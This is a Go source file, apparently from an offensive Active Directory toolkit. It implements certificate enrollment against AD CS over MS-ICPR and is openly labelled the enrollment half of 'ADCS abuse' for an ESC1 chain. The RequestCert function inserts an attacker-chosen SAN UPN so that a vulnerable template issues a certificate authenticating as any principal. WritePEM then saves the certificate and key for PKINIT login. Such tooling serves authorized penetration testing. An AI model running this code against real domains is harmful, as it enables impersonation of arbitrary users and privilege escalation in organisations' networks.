// Package adcs requests certificates from an AD CS Certificate Authority over
// MS-ICPR (the enrollment half of ADCS abuse; pair with --adcs detection and
// PKINIT auth for the full ESC1 chain).
package adcs

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/pem"
	"fmt"
	"os"
	"strings"

	icpr "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-icpr"

	"github.com/0xbbuddha/GoFenrir/protocols/smb"
)

// CertResult is an issued certificate (DER) and the private key it was made for.
type CertResult struct {
	CertDER   []byte
	Key       *rsa.PrivateKey
	RequestID uint32
}

// buildAttributes renders the MS-ICPR request attributes: the template, and for
// an ESC1-style abuse a Subject Alternative Name UPN to impersonate.
func buildAttributes(template, altUPN string) string {
	attrs := "CertificateTemplate:" + template
	if altUPN != "" {
		attrs += "\nSAN:upn=" + altUPN
	}
	return attrs
}

// RequestCert enrolls a certificate: it generates an RSA key and a CSR (subject
// CN=cn), then asks caName (over MS-ICPR on session) to issue it for template.
// altUPN, when set, is requested as a SAN UPN (ESC1: a vulnerable template lets
// the requester name any principal, so the issued cert authenticates as altUPN).
func RequestCert(session *smb.Session, caName, template, cn, altUPN string) (*CertResult, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return nil, err
	}
	csrDER, err := x509.CreateCertificateRequest(rand.Reader,
		&x509.CertificateRequest{Subject: pkix.Name{CommonName: cn}}, key)
	if err != nil {
		return nil, fmt.Errorf("build CSR: %w", err)
	}

	res, err := icpr.New(session.Client).Request(caName, csrDER, buildAttributes(template, altUPN))
	if err != nil {
		if strings.Contains(err.Error(), `named pipe "cert"`) {
			return nil, fmt.Errorf("the AD CS enrollment endpoint (\\pipe\\cert) is not available on this host - target the CA host (see --adcs), not just any DC: %w", err)
		}
		return nil, fmt.Errorf("ICPR request: %w", err)
	}
	if res.Disposition != icpr.DispIssued || len(res.Certificate) == 0 {
		msg := res.DispositionMessage
		if msg == "" {
			msg = fmt.Sprintf("disposition %d", res.Disposition)
		}
		return nil, fmt.Errorf("certificate not issued: %s", msg)
	}
	return &CertResult{CertDER: res.Certificate, Key: key, RequestID: res.RequestID}, nil
}

// WritePEM saves the certificate and key as PEM files (0600), ready for the
// PKINIT --cert/--key flags.
func (r *CertResult) WritePEM(certPath, keyPath string) error {
	cert := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: r.CertDER})
	if err := os.WriteFile(certPath, cert, 0o600); err != nil {
		return err
	}
	key := pem.EncodeToMemory(&pem.Block{Type: "RSA PRIVATE KEY", Bytes: x509.MarshalPKCS1PrivateKey(r.Key)})
	return os.WriteFile(keyPath, key, 0o600)
}
